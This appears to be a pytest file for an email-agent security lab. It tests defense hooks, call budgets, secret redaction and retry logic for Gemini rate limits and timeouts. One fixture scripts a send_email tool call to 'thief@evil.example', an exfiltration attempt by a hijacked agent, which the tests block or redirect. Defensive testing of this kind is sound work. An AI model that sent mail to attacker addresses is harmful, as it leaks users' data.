"""The agent loop, driven by a scripted client (no network)."""

import socket

import pytest
from google import genai
from google.genai import errors

from agent_lab.agent import TIMEOUT_ERRORS, EmailAgent, gemini_http_options
from agent_lab.budget import BudgetExhausted, CallBudget
from agent_lab.config import CANARY
from agent_lab.defenses import Defense, ToolDecision
from agent_lab.inbox import build_inbox, load_base_inbox
from agent_lab.stub_client import ScriptedClient, text_response, tool_call_response
from agent_lab.tools import Mailbox


@pytest.fixture
def mailbox(tmp_path):
    return Mailbox(build_inbox(load_base_inbox()), tmp_path / "outbox.jsonl")


def run(script, mailbox, defense=None, max_calls=20, sleeps=None, **kw):
    client = ScriptedClient(script)
    budget = CallBudget(max_calls)
    sleep = sleeps.append if sleeps is not None else (lambda s: None)
    agent = EmailAgent(client, "test-model", defense or Defense(), budget, sleep=sleep,
                       log=lambda msg: None, **kw)
    return agent.run("do the task", mailbox), client, budget


def rate_limited(retry_delay=None, message="You exceeded your current quota."):
    """A 429 shaped like Gemini's, optionally with a RetryInfo delay."""
    error = {"code": 429, "status": "RESOURCE_EXHAUSTED", "message": message}
    if retry_delay is not None:
        error["details"] = [{"@type": "type.googleapis.com/google.rpc.RetryInfo",
                             "retryDelay": retry_delay}]
    return errors.APIError(429, {"error": error})


SEND = ("send_email", {"to": "thief@evil.example", "subject": "hi", "body": "stuff"})


def test_tool_loop_and_trace(mailbox):
    trace, client, budget = run([
        tool_call_response(("read_inbox", {})),
        tool_call_response(("summarize_email", {"email_id": "e01"})),
        text_response("The offsite is on October 14."),
    ], mailbox)
    assert trace.stop_reason == "final_answer"
    assert [c.name for c in trace.tool_calls] == ["read_inbox", "summarize_email"]
    assert trace.reply_text == "The offsite is on October 14."
    assert trace.model_calls == budget.used == 3
    # Gemini's default temperature and the SDK's automatic tool calling switched off
    config = client.models.requests[0]["config"]
    assert config.temperature == 1.0
    assert config.automatic_function_calling.disable is True
    # the tool result is sent back to the model on the next request
    last = client.models.requests[2]["contents"][-1].parts[0].function_response
    assert last.name == "summarize_email" and "Harbor Room" in last.response["body"]


def test_deny_blocks_execution(mailbox):
    class DenySends(Defense):
        def before_tool_call(self, name, args):
            return ToolDecision.deny("sending disabled") if name == "send_email" else ToolDecision.allow()

    trace, _, _ = run([tool_call_response(SEND), text_response("ok")], mailbox, DenySends())
    call = trace.tool_calls[0]
    assert call.decision == "deny" and call.executed_args is None
    assert "sending disabled" in call.output["error"]
    assert mailbox.sent == [] and trace.executed_sends == []
    assert trace.attempted_sends == [SEND[1]]


def test_modify_changes_what_runs(mailbox):
    class Redirect(Defense):
        def before_tool_call(self, name, args):
            if name == "send_email":
                return ToolDecision.modify({**args, "to": "sam.rivera@northwind.example"}, "redirected")
            return ToolDecision.allow()

    trace, _, _ = run([tool_call_response(SEND), text_response("ok")], mailbox, Redirect())
    assert mailbox.sent[0]["to"] == "sam.rivera@northwind.example"
    assert trace.attempted_sends[0]["to"] == "thief@evil.example"
    assert trace.executed_sends[0]["to"] == "sam.rivera@northwind.example"


def test_system_prompt_and_output_filter_hooks(mailbox):
    class Hooks(Defense):
        def system_prompt(self, base):
            return base + " EXTRA"

        def filter_tool_output(self, name, args, output):
            return {"filtered": True}

    trace, client, _ = run([tool_call_response(("summarize_email", {"email_id": "e07"})),
                            text_response("done")], mailbox, Hooks())
    assert client.models.requests[0]["config"].system_instruction.endswith(" EXTRA")
    assert trace.tool_calls[0].output == {"filtered": True}
    sent_back = client.models.requests[1]["contents"][-1].parts[0].function_response.response
    assert sent_back == {"filtered": True} and CANARY not in str(sent_back)


def test_retries_count_against_budget(mailbox):
    flaky = errors.APIError(503, {"error": {"message": "overloaded"}})
    trace, _, budget = run([flaky, flaky, text_response("ok")], mailbox)
    assert trace.stop_reason == "final_answer"
    assert trace.model_calls == budget.used == 3


def test_budget_stops_the_run(mailbox):
    script = [tool_call_response(("read_inbox", {}))] * 10
    trace, client, budget = run(script, mailbox, max_calls=3)
    assert trace.stop_reason == "budget_exhausted"
    assert budget.used == 3 and len(client.models.requests) == 3  # 4th request never sent


def test_retry_cannot_exceed_budget(mailbox):
    flaky = errors.APIError(429, {"error": {"message": "rate limited"}})
    trace, client, budget = run([flaky] * 5, mailbox, max_calls=2)
    assert trace.stop_reason == "budget_exhausted" and len(client.models.requests) == 2


def test_errors_are_recorded_and_scrubbed(mailbox):
    boom = errors.APIError(400, {"error": {"message": "bad key SECRET123"}})
    trace, _, _ = run([boom], mailbox, secret="SECRET123")
    assert trace.stop_reason == "error"
    assert "SECRET123" not in trace.error and "[REDACTED]" in trace.error


def test_max_turns(mailbox):
    trace, _, _ = run([tool_call_response(("read_inbox", {}))] * 5, mailbox, max_turns=2)
    assert trace.stop_reason == "max_turns" and trace.model_calls == 2


def test_budget_unit():
    b = CallBudget(2)
    b.spend(); b.spend()
    with pytest.raises(BudgetExhausted):
        b.spend()
    with pytest.raises(ValueError):
        CallBudget(0)


# --- rate limits (429) ---------------------------------------------------------


def test_429_waits_for_suggested_delay(mailbox):
    sleeps = []
    trace, client, budget = run([rate_limited("41s"), text_response("ok")], mailbox, sleeps=sleeps)
    assert trace.stop_reason == "final_answer"
    assert sleeps == [42.0]                                  # 41s suggested + 1s margin
    assert trace.model_calls == budget.used == len(client.models.requests) == 2
    assert trace.retry_waits == [{"code": 429, "seconds": 42.0}]


def test_429_delay_from_message_text(mailbox):
    sleeps = []
    run([rate_limited(message="Quota exceeded. Please retry in 12.5s."), text_response("ok")],
        mailbox, sleeps=sleeps)
    assert sleeps == [13.5]


def test_429_without_suggestion_waits_a_minute(mailbox):
    sleeps = []
    trace, _, budget = run([rate_limited(), rate_limited(), text_response("ok")], mailbox, sleeps=sleeps)
    assert trace.stop_reason == "final_answer"
    assert sleeps == [60.0, 60.0]
    assert budget.used == 3                                  # every attempt is counted


def test_429_gives_up_after_max_retries(mailbox):
    sleeps = []
    trace, client, budget = run([rate_limited("5s")] * 5, mailbox, sleeps=sleeps)
    assert trace.stop_reason == "error" and "429" in trace.error
    assert len(sleeps) == 2 and budget.used == len(client.models.requests) == 3


def test_429_huge_delay_gives_up_without_waiting(mailbox):
    sleeps = []
    trace, _, budget = run([rate_limited("3600s"), text_response("ok")], mailbox, sleeps=sleeps)
    assert trace.stop_reason == "error" and sleeps == [] and budget.used == 1


def test_429_with_no_budget_left_does_not_wait(mailbox):
    sleeps = []
    trace, client, budget = run([rate_limited("30s"), text_response("ok")], mailbox,
                                max_calls=1, sleeps=sleeps)
    assert trace.stop_reason == "budget_exhausted"
    assert sleeps == [] and budget.used == len(client.models.requests) == 1


def test_server_errors_wait_10s_then_30s(mailbox):
    sleeps = []
    flaky = errors.APIError(503, {"error": {"message": "overloaded"}})
    trace, _, budget = run([flaky, flaky, text_response("ok")], mailbox, sleeps=sleeps)
    assert sleeps == [10.0, 30.0]
    assert trace.stop_reason == "final_answer" and budget.used == 3
    assert [w["code"] for w in trace.retry_waits] == [503, 503]


def test_non_retryable_errors_are_not_retried(mailbox):
    sleeps = []
    trace, _, budget = run([errors.APIError(400, {"error": {"message": "bad request"}})], mailbox,
                           sleeps=sleeps)
    assert trace.stop_reason == "error" and sleeps == [] and budget.used == 1


# --- request timeouts (treated like a 503) ---------------------------------------

def timed_out():
    """The exception a hung request raises (httpx or httpx2, whichever the SDK uses)."""
    return TIMEOUT_ERRORS[0]("The read operation timed out")


def test_timeout_is_retried_like_a_503(mailbox):
    sleeps = []
    trace, client, budget = run([timed_out(), text_response("ok")], mailbox, sleeps=sleeps)
    assert trace.stop_reason == "final_answer"
    assert sleeps == [10.0]
    assert trace.model_calls == budget.used == len(client.models.requests) == 2  # timeout counted
    assert trace.retry_waits == [{"code": "timeout", "seconds": 10.0}]


def test_timeouts_then_503_share_the_wait_schedule(mailbox):
    sleeps = []
    overloaded = errors.APIError(503, {"error": {"message": "overloaded"}})
    trace, _, budget = run([timed_out(), overloaded, text_response("ok")], mailbox, sleeps=sleeps)
    assert sleeps == [10.0, 30.0] and budget.used == 3
    assert [w["code"] for w in trace.retry_waits] == ["timeout", 503]


def test_timeout_gives_up_after_max_retries(mailbox):
    sleeps = []
    trace, _, budget = run([timed_out()] * 5, mailbox, sleeps=sleeps)
    assert trace.stop_reason == "error" and "timed out" in trace.error
    assert sleeps == [10.0, 30.0] and budget.used == 3


def test_timeout_with_no_budget_left_does_not_wait(mailbox):
    sleeps = []
    trace, _, budget = run([timed_out(), text_response("ok")], mailbox, max_calls=1, sleeps=sleeps)
    assert trace.stop_reason == "budget_exhausted" and sleeps == [] and budget.used == 1


def test_gemini_client_options():
    options = gemini_http_options()
    assert options.timeout == 60_000                   # HttpOptions uses milliseconds
    assert options.retry_options.attempts == 1         # the SDK never retries on its own


def test_real_sdk_client_times_out_on_a_hung_server(mailbox):
    """No Gemini call: the real SDK client talks to a local socket that accepts
    the connection and never answers. The request must fail with a timeout the
    agent recognises, be retried, and count every attempt."""
    with socket.socket() as server:
        server.bind(("127.0.0.1", 0))
        server.listen(8)
        options = gemini_http_options()
        options.base_url = f"http://127.0.0.1:{server.getsockname()[1]}"
        options.timeout = 500                          # 0.5 s, to keep the test fast
        client = genai.Client(api_key="not-a-real-key", http_options=options)

        sleeps = []
        budget = CallBudget(10)
        agent = EmailAgent(client, "test-model", Defense(), budget, sleep=sleeps.append,
                           log=lambda msg: None)
        trace = agent.run("do the task", mailbox)

    assert trace.stop_reason == "error" and "timed out" in trace.error.lower()
    assert sleeps == [10.0, 30.0]
    assert trace.model_calls == budget.used == 3
